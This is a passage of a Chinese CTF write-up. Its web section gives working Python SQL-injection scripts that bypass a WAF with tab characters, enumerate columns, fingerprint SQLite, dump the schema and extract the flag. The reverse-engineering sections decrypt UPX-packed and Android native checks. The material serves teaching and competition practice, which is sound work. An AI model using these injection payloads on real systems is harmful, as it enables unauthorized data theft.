90                test_payload = item.format(word="union")
91            else:
92                # 模板: 3<payload> -> 预期结果不变或报错
93                test_payload = f"3{item}"
94
95            resp = get_response(test_payload)
96
97            if is_blocked(resp):
98                print(f"{Fore.RED}[-] BLOCKED : {test_payload}")
99                continue
100
101            # 如果没被拦截，分析响应
102            # 响应和成功基线完全一样，说明payload被忽略或等效
103            if resp.text == baseline_success.text:
104                print(f"{Fore.GREEN}[+] ALLOWED (Ignored/Equivalent): {test_payload}")
105            # 响应和未找到基线一样，说明payload造成了逻辑假
106            elif resp.text == baseline_notfound.text:
107                 print(f"{Fore.CYAN}[+] ALLOWED (Resulted in False): {test_payload}")
108            # 响应内容不同，说明payload被执行并改变了结果！这是重大发现！
109            else:
110                print(f"{Fore.MAGENTA}{Style.BRIGHT}[*] POTENTIAL FIND! (Result Changed): {test_payload} -> Len={len(resp.text)}")
111
112        time.sleep(0.5)
113
114if __name__ == "__main__":
115    run_discovery()
```

**结论:** 几乎所有常见的空白符、注释符、逗号和括号都被 WAF 拦截，唯一的例外是 **Tab 字符 (`%09`)**，所有后续的 payload 都将使用 `%09` 代替空格

---

**Step 3: 信息收集**

确定真实列数：

python

```python
1import requests
2from colorama import init, Fore, Style
3import sys
4init(autoreset=True)
5
6# --- 配置区 ---
7# 请将此 URL 替换为您的目标 URL
8BASE_URL = "https://.../query.php"
9# 测试的最大列数
10MAX_COLUMNS_TO_TEST = 25
11
12def find_true_column_count():
13    """
14    通过系统性地测试 ORDER BY 子句，来精确地确定 SQL 查询返回的真实列数
15    """
16    print(f"{Fore.CYAN}[*] 目标 URL: {BASE_URL}")
17    print("-" * 50)
18
19    last_successful_count = 0
20
21    for i in range(1, MAX_COLUMNS_TO_TEST + 1):
22        # 构造 payload，例如: "1 order by 1", "1 order by 2", ...
23        # 使用 \t (制表符) 代替空格，requests 库会自动将其 URL 编码为 %09
24        payload = f"1\torder\tby\t{i}"
25        params = {'id': payload}
26
27        try:
28            print(f"{Style.DIM}  -> 正在测试 ORDER BY {i}...", end="")
29
30            # 发送 GET 请求，设置一个合理的超时时间
31            resp = requests.get(BASE_URL, params=params, timeout=10)
32
33            # --- 判断逻辑 ---
34            # 成功的标志: HTTP 状态码为 200，并且响应内容中不包含已知的错误指示词。
35            # SQLite 的列数超出范围错误信息中通常包含 "out of range"。
36            if resp.status_code == 200 and "error" not in resp.text.lower() and "out of range" not in resp.text.lower():
37                print(f" -> {Fore.GREEN}成功")
38                # 如果成功，更新最后一次成功的计数值
39                last_successful_count = i
40            else:
41                # 任何非 200 状态码或包含错误信息的响应都意味着失败
42                print(f" -> {Fore.RED}失败!")
43                print(f"    (状态码: {resp.status_code}, 响应片段: '{resp.text[:50].strip()}...')")
44
45                # 既然在第 i 列失败了，那么真实列数就是 i - 1
46                if last_successful_count > 0:
47                    print("-" * 50)
48                    print(f"{Fore.GREEN}{Style.BRIGHT}[+] 探测完成！")
49                    print(f"{Fore.YELLOW}    查询在尝试第 {i} 列时失败。")
50                    print(f"{Fore.YELLOW}    因此，原始查询的真实列数是: {last_successful_count}")
51                    print("-" * 50)
52                    return last_successful_count
53                else:
54                    # 如果连 order by 1 都失败了，说明存在其他问题
55                    print(f"{Fore.RED}[!] 错误: 'ORDER BY 1' 失败。请检查 URL、网络或 WAF 规则。")
56                    return 0
57
58        except requests.exceptions.RequestException as e:
59            print(f" -> {Fore.RED}发生网络错误: {e}")
60            print(f"{Fore.RED}[!] 因网络问题导致测试中断。")
61            return 0
62
63    print(f"\n{Fore.YELLOW}[!] 警告: 测试已达到上限 ({MAX_COLUMNS_TO_TEST}列) 仍未失败。")
64    print(f"    查询可能支持超过 {last_successful_count} 列，或者判断逻辑需要调整。")
65    return last_successful_count
66
67
68if __name__ == "__main__":
69    true_count = find_true_column_count()
70
71    if true_count > 0:
72        print(f"\n脚本执行完毕。最终确定的列数为 {true_count}。")
73    else:
74        print("\n脚本执行完毕，但未能确定列数。")
```

**测试结果:**
脚本在 `ORDER BY 6` 时失败，证明了**原始查询的真实列数是 5**

数据库指纹识别与结构探测：

python

```python
1import requests
2import json
3from colorama import init, Fore, Style
4import sys
5init(autoreset=True)
6
7# --- 配置区 ---
8BASE_URL = "https://.../query.php"
9# 真实列数
10KNOWN_COLUMN_COUNT = 5
11
12def reconnaissance_scout():
13    """
14    一个用于数据库指纹识别和结构探测的完整脚本
15    """
16    print(f"{Fore.CYAN}[*] 目标 URL: {BASE_URL}")
17    print(f"{Fore.CYAN}[*] 已知列数: {KNOWN_COLUMN_COUNT}")
18    print("-" * 60)
19
20    # --- 步骤 1: 数据库指纹识别 ---
21    print(f"{Fore.YELLOW}[Step 1] 正在进行数据库指纹识别...")
22
23    # 构造一个必然会失败的查询，用于触发数据库特定的错误信息
24    # 我们查询一个几乎不可能存在的表名
25    payload_error = "0\tunion\tselect\t" + "\t,".join(["1"] * KNOWN_COLUMN_COUNT) + "\tfrom\ta_very_non_existent_table_123"
26    # 注意：上述 payload 包含了逗号，在本次特定挑战中无法使用。
27    # 因此，我们采用更直接的方法：查询一个不存在的表，并期望后端代码能返回错误。
28    # 这种方法依赖于后端是否会暴露数据库错误。
29    payload_error_no_comma = "0\tunion\tselect\t*\tfrom\ta_very_non_existent_table_123"
30    params_error = {'id': payload_error_no_comma}
31
32    db_type = "Unknown"
33
34    try:
35        print(f"{Style.DIM}  -> 发送探测请求以触发错误...")
36        resp_error = requests.get(BASE_URL, params=params_error, timeout=10)
37        error_text = resp_error.text.lower()
38
39        # 根据不同数据库的典型错误信息进行判断
40        if "unable to prepare statement" in error_text:
41            db_type = "SQLite"
42            print(f"{Fore.GREEN}[+] 指纹识别成功: {Style.BRIGHT}SQLite")
43        elif "you have an error in your sql syntax" in error_text:
44            db_type = "MySQL"
45            print(f"{Fore.GREEN}[+] 指纹识别成功: {Style.BRIGHT}MySQL")
46        elif "syntax error at or near" in error_text:
47            db_type = "PostgreSQL"
48            print(f"{Fore.GREEN}[+] 指纹识别成功: {Style.BRIGHT}PostgreSQL")
49        else:
50            print(f"{Fore.YELLOW}[-] 指纹识别失败: 未能从错误信息中识别出数据库类型。")
51            print(f"    原始错误响应: {resp_error.text[:100]}")
52
53    except requests.exceptions.RequestException as e:
54        print(f"{Fore.RED}[!] 指纹识别失败: 发生网络错误 {e}")
55        return # 如果无法识别数据库，后续步骤也无法进行
56
57    print("-" * 60)
58
59    # --- 步骤 2: 数据库结构探测 ---
60    if db_type == "Unknown":
61        print(f"{Fore.RED}[!] 由于未能识别数据库类型，无法进行结构探测")
62        return
63
64    print(f"{Fore.YELLOW}[Step 2] 正在探测 {db_type} 数据库的结构...")
65
66    # 根据已识别的数据库类型，选择查询对应的系统表
67    if db_type == "SQLite":
68        # SQLite 的元数据表是 sqlite_master，它恰好有5列，完美匹配！
69        payload_schema = "0\tunion\tselect\t*\tfrom\tsqlite_master"
70    elif db_type == "MySQL":
71        # MySQL 需要从 information_schema.tables 中构造5列
72        payload_schema = "0\tunion\tselect\ttable_catalog,table_schema,table_name,table_type,null\tfrom\tinformation_schema.tables"
73        print(f"{Fore.YELLOW}[!] MySQL 的 payload 包含逗号，在本次特定挑战中可能无法使用")
74    else:
75        print(f"{Fore.RED}[!] 尚未为 {db_type} 实现结构探测逻辑。")
76        return
77
78    params_schema = {'id': payload_schema}
79
80    try:
81        print(f"{Style.DIM}  -> 正在查询系统表以获取所有表信息...")
82        resp_schema = requests.get(BASE_URL, params=params_schema, timeout=10)
83
84        if resp_schema.status_code == 200 and "error" not in resp_schema.text.lower():
85            print(f"{Fore.GREEN}[+] 成功获取数据库结构")
86
87            try:
88                schema_data = json.loads(resp_schema.text)
89                print(f"{Fore.CYAN}--- 数据库结构详情 ---")
90
91                for item in schema_data:
92                    # 根据 SQLite 的返回格式进行解析
93                    if db_type == "SQLite":
94                        obj_type = item.get('id', 'N/A')
95                        obj_name = item.get('cpu', 'N/A')
96                        table_name = item.get('ram', 'N/A')
97                        sql_statement = item.get('lastChecked', 'N/A')
98                        if obj_type == "table":
99                             print(f"  - 表名: {Fore.WHITE}{Style.BRIGHT}{obj_name}{Style.RESET_ALL}")
100                             print(f"    - 所属表: {table_name}")
101                             print(f"    - 创建语句: {sql_statement}")
102
103                print(f"{Fore.CYAN}------------------------")
104
105            except json.JSONDecodeError:
106                print(f"{Fore.RED}[!] 获取结构成功，但响应不是有效的 JSON 格式")
107                print(f"    原始响应:\n{resp_schema.text}")
108        else:
109            print(f"{Fore.RED}[!] 结构探测失败")
110            print(f"    状态码: {resp_schema.status_code}, 响应: {resp_schema.text[:100]}")
111
112    except requests.exceptions.RequestException as e:
113        print(f"{Fore.RED}[!] 结构探测失败: 发生网络错误 {e}")
114
115
116if __name__ == "__main__":
117    reconnaissance_scout()
```

**测试结果:**

1. 查询不存在的表时，返回了包含 `Unable to prepare statement` 的错误，这是 **SQLite** 的典型特征。
2. 查询 `sqlite_master` 成功，返回了数据库的完整结构：

   text

   ```
   1  - 表名: node_status
   2    - 所属表: node_status
   3    - 创建语句: CREATE TABLE node_status (
   4    node_id INTEGER PRIMARY KEY,
   5    cpu_usage VARCHAR(10),
   6    ram_usage VARCHAR(10),
   7    status VARCHAR(15) CHECK(status IN ('Online','Offline','Maintenance')),
   8    last_checked DATETIME DEFAULT CURRENT_TIMESTAMP
   9)
   10  - 表名: sqlite_sequence
   11    - 所属表: sqlite_sequence
   12    - 创建语句: CREATE TABLE sqlite_sequence(name,seq)
   13  - 表名: sys_config
   14    - 所属表: sys_config
   15    - 创建语句: CREATE TABLE sys_config (
   16    id INTEGER PRIMARY KEY AUTOINCREMENT,
   17    config_key VARCHAR(50) UNIQUE,
   18    config_value TEXT
   19)
   ```

   **结论:** 数据库为 SQLite，存在 `node_status` (5列), `sqlite_sequence` (2列), 和 `sys_config` (3列) 三个表，flag 很有可能在 `sys_config` 中

---

**Step 5: 跨表拼接**

目标 `sys_config` 是 3 列，而 `UNION` 需要 5 列，且我们无法用逗号添加 `NULL` 来补齐，`sys_config` 表无法通过常规的 `UNION SELECT *` 读取。既然无法直接读取，我们就必须创造一个列数为 5 的数据源。我们有 `sys_config` (3列) 和 `sqlite_sequence` (2列)，在 SQL 中可以用 `JOIN` 将两个表横向连接，列数正好是 5。

python

```python
1import requests
2import json
3
4# --- 配置 ---
5# 请再次确认 URL 是否有效
6BASE_URL = "https://.../query.php"
7
8def main():
9    """
10    通过 JOIN 两个列数不足的表来构造一个5列表，从而读取 sys_config 和 sqlite_sequence 的内容
11    """
12
13    # 构造终极 Payload:
14    # 0 union select * from sys_config join sqlite_sequence
15    # 使用 \t 来代替空格
16    payload = "0\tunion\tselect\t*\tfrom\tsys_config\tjoin\tsqlite_sequence"
17    params = {'id': payload}
18
19    try:
20        resp = requests.get(BASE_URL, params=params, timeout=10)
21
22        print(f"\n-------------------- 最终查询结果 --------------------")
23        try:
24            parsed_json = json.loads(resp.text)
25            pretty_json = json.dumps(parsed_json, indent=4)
26            print(pretty_json)
27        except json.JSONDecodeError:
28            print(resp.text)
29            print(f"\n[!] 攻击失败。服务器返回了非预期的格式。")
30
31    except requests.exceptions.RequestException as e:
32        print(f"[!]: 发生网络错误: {e}")
33
34    print(f"------------------------------------------------------")
35
36
37if __name__ == "__main__":
38    main()
```

服务器返回以下数据：

json

```json
1[
2    {
3        "id": 2,
4        "cpu": "flag",
5        "ram": "flag{4509550e-6eeb-4822-8b32-6c5015a1fc49}",
6        "status": "sys_config",
7        "lastChecked": 2
8    }
9]
```

#### FLAG

flag

```
🚩flag{4509550e-6eeb-4822-8b32-6c5015a1fc49}
```

## Reverse

### 尤皮·埃克斯历险记（1）

#### Challenge

> 你是一个生活在希尔大陆的小有名气的骑士，有一天，一个自称代号「尤皮·埃克斯」（UP·X）的骑士找到你，“来和我切磋吧！”他朝你嚷道。“
>
> 你有什么特殊本领或者特长吗？”
>
> “我的‘尤皮·埃克斯’盔甲非常精良，能保护我不被刀剑所伤，还会自动阻止试图解析我的盔甲的特殊能力的人！如果你不信，就来试试挑战我吧！”
>
> 【难度：简单】

#### Solution

upx 脱壳之后丢给 mcp 分析：

> 我们已拿到主逻辑与加密函数。判定条件为：
>
> - 先对输入做 encrypt，得到 out。
> - 再逐字节 out[i] XOR K 与目标字节比较，K=0x3C（无调试器）或 K=0xC3（被调试）。
> - 长度必须为 34。
> - 目标字节序列来源：24 字节字面量 `isfhGJ\tt~~cU\ny\nuTjcj\tT~~cj` + 8 字节 QWORD 0x5047B777E756451 + 2 字节 16753（LE 为 0x71,0x41）。
>
> 为直接复原 flag，我将用系统 Python 计算：先构造目标 34 字节，XOR 0x3C 得到期望的加密输出，再按 encrypt 规则反推原始输入：
>
> - 若 out 为 ‘0’..‘9’，原字符为 chr(105 - out)
> - 否则试图解 letter：c = (-69 - out) mod 256，若为字母则取该字母
> - 否则原字符 = out（非字母数字保持不变）

python

```python
1import struct
2
3def build_target_bytes():
4    # 24-byte literal with tabs/newlines exactly as in binary
5    literal = b"isfhGJ\tt~cU\ny\nuTjcj\tT~cj"
6    # overwrite next 8 bytes via QWORD at index 3 (little-endian)
7    qword = struct.pack("<Q", 0x5047B777E756451)
8    # then 2 bytes from n16753 (little-endian)
9    hword = struct.pack("<H", 16753)
10    # total expected length is 34 bytes
11    return literal + qword + hword
12
13def invert_encrypt_byte(o):
14    # digit branch: if original C was '0'..'9', output O = 105 - C, so C = 105 - O
15    if 48 <= o <= 57:
16        return 105 - o
17    # letter branch: O = (-69 - C) mod 256, invert as C = (-69 - O) mod 256, must be alphabetic
18    c = (-69 - o) & 0xFF
19    if (65 <= c <= 90) or (97 <= c <= 122):
20        return c
21    # other chars unchanged through encrypt
22    return o
23
24def recover_flag(K):
25    target = build_target_bytes()
26    out_enc = bytes(b ^ K for b in target)  # this is encrypt(input) result used in comparison
27    orig = bytes(invert_encrypt_byte(o) for o in out_enc)
28    try:
29        return orig.decode("ascii")
30    except UnicodeDecodeError:
31        return orig.decode("latin1")
32
33def main():
34    print("K=0x3C (no debugger):", recover_flag(0x3C))
35    print("K=0xC3 (debugger present):", recover_flag(0xC3))
36
37if __name__ == "__main__":
38    print("Length check (should be 34):", len(build_target_bytes()))
39    main()
```

#### FLAG

flag

```
🚩flag{E4sy_R3v3rSe_e4Sy_eNcrypt10n}
```

### OhNativeEnc

#### Challenge

> 安卓的native代码在哪呢
>
> 【难度：简单】

#### Solution

先查看主函数 `MainActivity`

java

```java
1package work.pangbai.ohnativeenc;
2
3import android.content.DialogInterface;
4import android.os.Bundle;
5import android.view.Menu;
6import android.view.MenuItem;
7import android.view.View;
8import androidx.appcompat.app.AppCompatActivity;
9import androidx.navigation.NavController;
10import androidx.navigation.Navigation;
11import androidx.navigation.ui.AppBarConfiguration;
12import androidx.navigation.ui.NavigationUI;
13import com.google.android.material.dialog.MaterialAlertDialogBuilder;
14import com.google.android.material.snackbar.Snackbar;
15import work.pangbai.ohnativeenc.databinding.ActivityMainBinding;
16
17/* loaded from: classes2.dex */
18public class MainActivity extends AppCompatActivity {
19    private AppBarConfiguration appBarConfiguration;
20    private ActivityMainBinding binding;
21
22    @Override // androidx.fragment.app.FragmentActivity, androidx.activity.ComponentActivity, androidx.core.app.ComponentActivity, android.app.Activity
23    protected void onCreate(Bundle bundle) {
24        super.onCreate(bundle);
25        ActivityMainBinding inflate = ActivityMainBinding.inflate(getLayoutInflater());
26        this.binding = inflate;
27        setContentView(inflate.getRoot());
28        setSupportActionBar(this.binding.toolbar);
29        NavController findNavController = Navigation.findNavController(this, R.id.nav_host_fragment_content_main);
30        AppBarConfiguration build = new AppBarConfiguration.Builder(findNavController.getGraph()).build();
31        this.appBarConfiguration = build;
32        NavigationUI.setupActionBarWithNavController(this, findNavController, build);
33        this.binding.fab.setOnClickListener(new View.OnClickListener() { // from class: work.pangbai.ohnativeenc.MainActivity.1
34            @Override // android.view.View.OnClickListener
35            public void onClick(View view) {
36                Snackbar.make(view, "喵喵喵，需要分析的代码不在Java代码里呢，你能看看lib里的so文件吗", 0).setAnchorView(R.id.fab).setAction("Action", (View.OnClickListener) null).show();
37            }
38        });
39    }
40
41    @Override // android.app.Activity
42    public boolean onCreateOptionsMenu(Menu menu) {
43        getMenuInflater().inflate(R.menu.menu_main, menu);
44        return true;
45    }
46
47    @Override // android.app.Activity
48    public boolean onOptionsItemSelected(MenuItem menuItem) {
49        if (menuItem.getItemId() == R.id.action_settings) {
50            new MaterialAlertDialogBuilder(this).setTitle((CharSequence) "NewStarCTF2025").setMessage((CharSequence) "欢迎参加 NewStarCTF2025，你需要解出类似于 flag{} 的文本，并在比赛平台提交").setPositiveButton((CharSequence) "OK", (DialogInterface.OnClickListener) null).create().show();
51            return true;
52        }
53        return super.onOptionsItemSelected(menuItem);
54    }
55
56    @Override // androidx.appcompat.app.AppCompatActivity
57    public boolean onSupportNavigateUp() {
58        return NavigationUI.navigateUp(Navigation.findNavController(this, R.id.nav_host_fragment_content_main), this.appBarConfiguration) || super.onSupportNavigateUp();
59    }
60}
```

里面提到 `喵喵喵，需要分析的代码不在Java代码里呢，你能看看lib里的so文件吗`，把 so 文件导出来用 IDA 打开分析，加密过程在 `Java_work_pangbai_ohnativeenc_FirstFragment_checkFlag` 函数里：

c

```c
1char __fastcall Java_work_pangbai_ohnativeenc_FirstFragment_checkFlag(__int64 a1, __int64 a2, __int64 a3)
2{
3  const char *src; // rbx
4  unsigned int v4; // edi
5  unsigned int v5; // r11d
6  unsigned int v6; // r12d
7  unsigned int v7; // edx
8  unsigned int v8; // r14d
9  unsigned int v9; // r9d
10  unsigned int v10; // r10d
11  unsigned int v11; // r13d
12  unsigned int i; // r15d
13  __int64 v13; // rax
14  int v14; // r14d
15  char v15; // al
16  __int64 n29; // rdx
17  unsigned __int64 n0x1F; // rsi
18  bool v18; // zf
19  bool v19; // cf
20  unsigned int v21; // [rsp+10h] [rbp-78h]
21  char dest[16]; // [rsp+30h] [rbp-58h] BYREF
22  __int128 v23; // [rsp+40h] [rbp-48h]
23  unsigned __int64 v24; // [rsp+50h] [rbp-38h]
24
25  v24 = __readfsqword(0x28u);
26  src = (const char *)(*(__int64 (__fastcall **)(__int64, __int64, _QWORD))(*(_QWORD *)a1 + 1352LL))(a1, a3, 0);
27  __android_log_print(4, "native", "input:%s", src);
28  v23 = 0;
29  *(_OWORD *)dest = 0;
30  strncpy(dest, src, 0x20u);
31  v4 = HIDWORD(v23);
32  v5 = *(_DWORD *)dest;
33  v6 = *(_DWORD *)&dest[4];
34  v7 = *(_DWORD *)&dest[12];
35  v8 = v23;
36  v9 = DWORD1(v23);
37  v10 = DWORD2(v23);
38  v11 = *(_DWORD *)&dest[8];
39  for ( i = 114514; i != 1488682; i += 114514 )
40  {
41    v21 = v8;
42    v13 = (i >> 2) & 3;
43    v14 = *(_DWORD *)&aThisisaxxteake[4 * v13];
44    v5 += (((v4 >> 5) ^ (4 * v6)) + ((v6 >> 3) ^ (16 * v4))) ^ ((i ^ v6) + (v14 ^ v4));
45    v6 += (((v5 >> 5) ^ (4 * v11)) + ((v11 >> 3) ^ (16 * v5)))
46        ^ ((i ^ v11) + (v5 ^ *(_DWORD *)&aThisisaxxteake[4 * ((i >> 2) & 3 ^ 1)]));
47    v11 += (((v6 >> 5) ^ (4 * v7)) + ((v7 >> 3) ^ (16 * v6)))
48         ^ ((i ^ v7) + (v6 ^ *(_DWORD *)&aThisisaxxteake[4 * ((i >> 2) & 3 ^ 2)]));
49    v7 += (((v11 >> 5) ^ (4 * v21)) + ((v21 >> 3) ^ (16 * v11)))
50        ^ ((i ^ v21) + (v11 ^ *(_DWORD *)&aThisisaxxteake[4 * ((unsigned int)v13 ^ 3)]));
51    v8 = v21 + ((((v7 >> 5) ^ (4 * v9)) + ((v9 >> 3) ^ (16 * v7))) ^ ((i ^ v9) + (v7 ^ v14)));
52    v9 += (((v8 >> 5) ^ (4 * v10)) + ((v10 >> 3) ^ (16 * v8)))
53        ^ ((i ^ v10) + (v8 ^ *(_DWORD *)&aThisisaxxteake[4 * ((i >> 2) & 3 ^ 1)]));
54    v10 += (((v9 >> 5) ^ (4 * v4)) + ((v4 >> 3) ^ (16 * v9)))
55         ^ ((i ^ v4) + (v9 ^ *(_DWORD *)&aThisisaxxteake[4 * ((i >> 2) & 3 ^ 2)]));
56    v4 += (((v10 >> 5) ^ (4 * v5)) + ((v5 >> 3) ^ (16 * v10)))
57        ^ ((i ^ v5) + (v10 ^ *(_DWORD *)&aThisisaxxteake[4 * ((unsigned int)v13 ^ 3)]));
58  }
59  *(_DWORD *)dest = v5;
60  *(_DWORD *)&dest[4] = v6;
61  *(_DWORD *)&dest[8] = v11;
62  *(_DWORD *)&dest[12] = v7;
63  *(_QWORD *)&v23 = __PAIR64__(v9, v8);
64  *((_QWORD *)&v23 + 1) = __PAIR64__(v4, v10);
65  v15 = 1;
66  if ( (_BYTE)v5 == mm[0] )
67  {
68    n29 = -1;
69    while ( 1 )
70    {
71      if ( dest[n29 + 2] != mm[n29 + 2] )
72        return v15 ^ 1;
73      if ( n29 == 29 )
74        break;
75      n0x1F = n29 + 2;
76      v18 = dest[n29 + 3] == mm[n29 + 3];
77      n29 += 2;
78      if ( !v18 )
79      {
80        v19 = n0x1F < 0x1F;
81LABEL_10:
82        v15 = v19;
83        return v15 ^ 1;
84      }
85    }
86    v19 = 0;
87    goto LABEL_10;
88  }
89  return v15 ^ 1;
90}
```

这是 FirstFragment 类中的一个 JNI 函数，名为 checkFlag，它的作用就是接收输入并加密，最后与一个预设的正确结果进行比较

先找到两个关键变量：

text

```
1.rodata:0000000000000670 aThisisaxxteake db 'ThisIsAXXteaKey',0  ; DATA XREF: Java_work_pangbai_ohnativeenc_FirstFragment_checkFlag+F8↓o
2.rodata:0000000000000670 _rodata         ends
```

text

```
1.data:0000000000003080 mm              db 0B6h, 53h, 6Eh, 4Dh, 77h, 5Dh, 8, 0D2h, 0FBh, 2Ch, 63h
2.data:0000000000003080                                         ; DATA XREF: LOAD:00000000000000F8↑o
3.data:0000000000003080                                         ; LOAD:0000000000000408↑o ...
4.data:000000000000308B                 db 1Eh, 0BBh, 7Bh, 1, 9Bh, 0F5h, 4, 6Ah, 0F4h, 0Eh, 84h
5.data:0000000000003096                 db 27h, 47h, 64h, 0A1h, 0E4h, 0D9h, 0EFh, 12h, 44h, 37h
6.data:0000000000003096 _data           ends
```

然后丢给 AI 写脚本：

python

```python
1import struct
2
3def decrypt(v_orig, key):
4    # Create a mutable copy of the data
5    v = list(v_orig)
6
7    # Algorithm parameters from the C code
8    delta = 114514
9
10    # Loop backwards through the 12 rounds
11    for i in range(12, 0, -1):
12        sum_val = i * delta
13
14        # Key schedule calculation for this round
15        e = (sum_val >> 2) & 3
16        k0 = key[e ^ 0]
17        k1 = key[e ^ 1]
18        k2 = key[e ^ 2]
19        k3 = key[e ^ 3]
20
21        # These are the encrypted values at the start of this decryption round
22        v5_new, v6_new, v11_new, v7_new, v8_new, v9_new, v10_new, v4_new = v
23
24        # Reverse the cascade operation step-by-step
25        # 1. Recover original v4
26        term = ((((v10_new >> 5) ^ (v5_new << 2)) + ((v5_new >> 3) ^ (v10_new << 4))) ^ ((sum_val ^ v5_new) + (k3 ^ v10_new)))
27        v4_old = (v4_new - term) & 0xFFFFFFFF
28
29        # 2. Recover original v10
30        term = ((((v9_new >> 5) ^ (v4_old << 2)) + ((v4_old >> 3) ^ (v9_new << 4))) ^ ((sum_val ^ v4_old) + (k2 ^ v9_new)))
31        v10_old = (v10_new - term) & 0xFFFFFFFF
32
33        # 3. Recover original v9
34        term = ((((v8_new >> 5) ^ (v10_old << 2)) + ((v10_old >> 3) ^ (v8_new << 4))) ^ ((sum_val ^ v10_old) + (k1 ^ v8_new)))
35        v9_old = (v9_new - term) & 0xFFFFFFFF
36
37        # 4. Recover original v8
38        term = ((((v7_new >> 5) ^ (v9_old << 2)) + ((v9_old >> 3) ^ (v7_new << 4))) ^ ((sum_val ^ v9_old) + (k0 ^ v7_new)))
39        v8_old = (v8_new - term) & 0xFFFFFFFF
40
41        # 5. Recover original v7
42        term = ((((v11_new >> 5) ^ (v8_old << 2)) + ((v8_old >> 3) ^ (v11_new << 4))) ^ ((sum_val ^ v8_old) + (k3 ^ v11_new)))
43        v7_old = (v7_new - term) & 0xFFFFFFFF
44
45        # 6. Recover original v11
46        term = ((((v6_new >> 5) ^ (v7_old << 2)) + ((v7_old >> 3) ^ (v6_new << 4))) ^ ((sum_val ^ v7_old) + (k2 ^ v6_new)))
47        v11_old = (v11_new - term) & 0xFFFFFFFF
48
49        # 7. Recover original v6
50        term = ((((v5_new >> 5) ^ (v11_old << 2)) + ((v11_old >> 3) ^ (v5_new << 4))) ^ ((sum_val ^ v11_old) + (k1 ^ v5_new)))
51        v6_old = (v6_new - term) & 0xFFFFFFFF
52
53        # 8. Recover original v5
54        term = ((((v4_old >> 5) ^ (v6_old << 2)) + ((v6_old >> 3) ^ (v4_old << 4))) ^ ((sum_val ^ v6_old) + (k0 ^ v4_old)))
55        v5_old = (v5_new - term) & 0xFFFFFFFF
56
57        # Update the main data block for the next round of decryption
58        v = [v5_old, v6_old, v11_old, v7_old, v8_old, v9_old, v10_old, v4_old]
59
60    return v
61
62# --- Key and Data ---
63key_str = b'ThisIsAXXteaKey\0'
64key = list(struct.unpack('<4I', key_str))
65
66mm_bytes = bytes([
67    0xB6, 0x53, 0x6E, 0x4D, 0x77, 0x5D, 0x08, 0xD2, 0xFB, 0x2C, 0x63, 0x1E,
68    0xBB, 0x7B, 0x01, 0x9B, 0xF5, 0x04, 0x6A, 0xF4, 0x0E, 0x84, 0x27, 0x47,
69    0x64, 0xA1, 0xE4, 0xD9, 0xEF, 0x12, 0x44, 0x37
70])
71v_encrypted = list(struct.unpack('<8I', mm_bytes))
72
73# --- Execute Decryption ---
74decrypted_data = decrypt(v_encrypted, key)
75
76# --- Format and Print Flag ---
77flag = b""
78for d in decrypted_data:
79    flag += struct.pack('<I', d)
80
81print(flag.decode('utf-8').strip('\x00'))
```

#### FLAG

flag

```
🚩flag{Ur_G00d_@_n@tive_Func}
```

### Forgotten_Code

#### Challenge

> 在清理一台古老服务器的硬盘时，我们发现了这个来自旧时代的编程遗迹。当时的开发者喜欢与机器直接对话。我们很难直接解读它，但也许你能重新整理这份文件，让你手上的工具再次发挥作用……
>
> 【难度：中等】

asm

```asm
1	.file	"chal.cpp"
2	.intel_syntax noprefix
3	.text
4	.section	.text$_Z5scanfPKcz,"x"
5	.linkonce discard
6	.globl	_Z5scanfPKcz
7	.def	_Z5scanfPKcz;	.scl	2;	.type	32;	.endef
8	.seh_proc	_Z5scanfPKcz
9_Z5scanfPKcz:
10.LFB39:
11	push	rbp
12	.seh_pushreg	rbp
13	push	rbx
14	.seh_pushreg	rbx
15	sub	rsp, 56
16	.seh_stackalloc	56
17	lea	rbp, 48[rsp]
18	.seh_setframe	rbp, 48
19	.seh_endprologue
20	mov	QWORD PTR 32[rbp], rcx
21	mov	QWORD PTR 40[rbp], rdx
22	mov	QWORD PTR 48[rbp], r8
23	mov	QWORD PTR 56[rbp], r9
24	lea	rax, 40[rbp]
25	mov	QWORD PTR -16[rbp], rax
26	mov	rbx, QWORD PTR -16[rbp]
27	mov	ecx, 0
28	mov	rax, QWORD PTR __imp___acrt_iob_func[rip]
29	call	rax
30	mov	rcx, rax
31	mov	rax, QWORD PTR 32[rbp]
32	mov	r8, rbx
33	mov	rdx, rax
34	call	__mingw_vfscanf
35	mov	DWORD PTR -4[rbp], eax
36	mov	eax, DWORD PTR -4[rbp]
37	add	rsp, 56
38	pop	rbx
39	pop	rbp
40	ret
41	.seh_endproc
42	.section	.text$_Z6printfPKcz,"x"
43	.linkonce discard
44	.globl	_Z6printfPKcz
45	.def	_Z6printfPKcz;	.scl	2;	.type	32;	.endef
46	.seh_proc	_Z6printfPKcz
47_Z6printfPKcz:
48.LFB45:
49	push	rbp
50	.seh_pushreg	rbp
51	push	rbx
52	.seh_pushreg	rbx
53	sub	rsp, 56
54	.seh_stackalloc	56
55	lea	rbp, 48[rsp]
56	.seh_setframe	rbp, 48
57	.seh_endprologue
58	mov	QWORD PTR 32[rbp], rcx
59	mov	QWORD PTR 40[rbp], rdx
60	mov	QWORD PTR 48[rbp], r8
61	mov	QWORD PTR 56[rbp], r9
62	lea	rax, 40[rbp]
63	mov	QWORD PTR -16[rbp], rax
64	mov	rbx, QWORD PTR -16[rbp]
65	mov	ecx, 1
66	mov	rax, QWORD PTR __imp___acrt_iob_func[rip]
67	call	rax
68	mov	rcx, rax
69	mov	rax, QWORD PTR 32[rbp]
70	mov	r8, rbx
71	mov	rdx, rax
72	call	__mingw_vfprintf
73	mov	DWORD PTR -4[rbp], eax
74	mov	eax, DWORD PTR -4[rbp]
75	add	rsp, 56
76	pop	rbx
77	pop	rbp
78	ret
79	.seh_endproc
80	.globl	ng
81	.data
82	.align 16
83ng:
84	.ascii "sp\177vuctp|xeb|hv~"
85	.globl	ezgm
86	.align 32
87ezgm:
88	.long	1210405119
89	.long	710975774
90	.long	-90350153
91	.long	-1958008304
92	.long	-745722482
93	.long	67707510
94	.long	-86515270
95	.long	-1728462407
96	.text
97	.globl	_Z2fnPj
98	.def	_Z2fnPj;	.scl	2;	.type	32;	.endef
99	.seh_proc	_Z2fnPj
100_Z2fnPj:
101.LFB188:
102	push	rbp
103	.seh_pushreg	rbp
104	mov	rbp, rsp
105	.seh_setframe	rbp, 0
106	sub	rsp, 48
107	.seh_stackalloc	48
108	.seh_endprologue
109	mov	QWORD PTR 16[rbp], rcx
110	mov	DWORD PTR -4[rbp], 0
111	jmp	.L6
112.L7:
113	mov	eax, DWORD PTR -4[rbp]
114	cdqe
115	lea	rdx, ng[rip]
116	movzx	eax, BYTE PTR [rax+rdx]
